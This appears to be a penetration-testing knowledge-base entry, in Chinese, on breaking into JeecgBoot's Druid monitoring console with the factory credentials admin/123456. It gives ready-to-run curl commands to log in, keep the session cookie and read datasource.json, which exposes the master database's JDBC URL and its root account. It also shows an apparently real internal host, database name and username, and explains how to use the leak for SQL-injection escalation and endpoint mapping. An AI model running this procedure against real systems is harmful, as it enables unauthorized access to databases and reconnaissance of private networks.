# JeecgBoot /jeecgbootdruid/：Druid 出厂口令 admin/123456 → 会话可读 master 数据源连接串

## 0. 前置与边界
- 目标同址部署 JeecgBoot（Spring Boot + Shiro），Druid `stat-view-servlet` 沿用出厂
  `loginUsername: admin` / `loginPassword: 123456`，且 `allow:` 为空（不限制来源 IP）
- 零既有凭据；只做默认/常见口令点验证，单入口 ≤50 发 / ≤5 分钟，命中即停
- 全程 `curl -sS -k --noproxy '*' --http1.1` 直连，串行 ≥2~3s；
  写面（`reset-all.json` 等）禁碰，只读 GET
- 若本机有 TUN/fake-IP/系统代理，不加 `--noproxy '*'` 会把 302 变成 200、丢 Set-Cookie → 典型假阴性

## 1. 本条核心判据：Druid 挂在哪个别名下，决定能不能取数
同一台机器上两个入口可以结论相反（本例实测）：

| 入口 | 行为 | 结论 |
|---|---|---|
| `/jeecgboot/druid/`（nginx 前缀转发，上游 contextPath `/jeecg-boot`） | submitLogin 正确口令只回 `200 / 0B`，**不下发 JSESSIONID**；所有 stat 数据叶统一 `{"ResultCode":-1,"Content":"Do not support this request, please contact with administrator."}` | 只受理口令，数据面封死（见 kb#11388，negative） |
| `/jeecgbootdruid/`（nginx alias 直接指向上游 `/jeecg-boot/druid/`，Cookie Path 匹配） | `200` + body `success` + `Set-Cookie: JSESSIONID=<REDACTED>; Path=/jeecg-boot`；带 Cookie 读 datasource.json 得 200/2188B | **可完整取数（本条）** |

操作含义：先打 `/jeecgbootdruid/`，再退 `/jeecgboot/druid/`；**不要**因为其中一个失败就判「默认口令不成立 / Druid 取不到数」。

## 2. 三步复现（只读）
```bash
H='http://<HOST>'; A=/jeecgbootdruid

# 0) 基线：未登录应 302，Location 就是上游真实 context path（不要自己硬拼前缀）
curl -sS -k --noproxy '*' --http1.1 -D - -o /dev/null "$H$A/datasource.json"
#   HTTP/1.1 302 Found / Content-Length: 0
#   Location: http://<HOST>/jeecg-boot/druid/login.html

# 1) 默认口令一发（命中判据：200 + body 恰为 success + Set-Cookie JSESSIONID）
curl -sS -k --noproxy '*' --http1.1 -c dj.jar -D - -o body.txt \
  -X POST "$H$A/submitLogin" \
  --data-urlencode 'loginUsername=admin' --data-urlencode 'loginPassword=123456'

# 2) 带会话取数（-c 与 -b 必须同一个 jar，否则会话没落盘，后续全 302）
curl -sS -k --noproxy '*' --http1.1 -b dj.jar "$H$A/datasource.json"
```

命中回显形态：
```json
{"ResultCode":1,"Content":[{
  "Identity":860422228,
  "Name":"master",
  "DbType":"mysql",
  "DriverClassName":"com.mysql.cj.jdbc.Driver",
  "URL":"jdbc:mysql://<rds-host>:3306/<db>?useUnicode=true...&allowPublicKeyRetrieval=true...",
  "UserName":"root"}]}
```

## 3. 泄露内容与判读
- `master` 数据源的真实 JDBC URL（云 RDS 主机名 + 端口 + 库名）、`DbType`、`DriverClassName`、`UserName`
- **Password 默认脱敏不回** —— 不要因为没看到口令就判「没价值」；URL/账号/内网坐标本身就是确定性前置信息
- 本例：RDS 主机名经 `getent hosts` 解析为内网 `172.20.151.72:3306`，库 `advert`，账号 `root`
- 可继续只读拉：`basic.json`（Druid/Java 版本、jar 绝对部署路径）、`sql.json`（全量真实 SQL 与表结构）、
  `weburi.json`（后端 URI 地图）、`websession.json`（活跃会话）——具体判读见 kb#10127

## 4. 拿到之后怎么用（不越界）
1. **内网坐标 + 高权账号**：这是数据库/内网段验证的准入信息，前提是已有内网立足点。
   从公网直连 RDS 通常不可达（本例 `/dev/tcp 172.20.151.72/3306` 8s 超时），**不要盲猜口令、不要写库**。
2. **给其它验证当判据**：`URL` 里有无 `allowMultiQueries=true` 直接决定 SQL 注入能否升级堆叠写库（见 kb#26639）。
3. **接口地图**：`weburi.json` 的带执行次数路由是匿名接口扫描 / 垂直越权普查的最高命中输入源。

## 5. 失败与假阴性清单
| 现象 | 原因 / 处理 |
|---|---|
| 302 到 `<ctx>/druid/login.html`（带口令也 302） | 该别名不建会话；换 `/jeecgbootdruid/` 等其它别名，或确认 `allow` 是否限了来源 IP |
| `200 / 0B` 无 Set-Cookie | 只受理口令（见上表第一行），不是「登录成功」 |
| 200 + 大体积 HTML | SPA 兜底页，不是 Druid；真 Druid JSON 必带 `{"ResultCode":..,"Content":..}` 信封 |
| 走代理后 302 变 200 | 必须 `--noproxy '*'`；python 用 `ProxyHandler({})` / `trust_env=False` |
| 只 `-b` 不 `-c` | 会话没落盘，后续全 302 |
| `submitLogin` 回 `error`(5B) | 口令已加固，本条不成立；转 Druid 暴露面判定（actuator/prometheus 反推 StatViewServlet） |

## 6. 关联
- kb#11388：同族/同机 `/jeecgboot/druid/` 的 negative 结论与「无状态凭据 oracle」判据
- kb#10127：Druid 默认口令命中后的完整只读取证清单（含 SQL 计数差分 oracle）
- kb#26639：用 `datasource.json` 的 `allowMultiQueries` 判定注入能否升级写库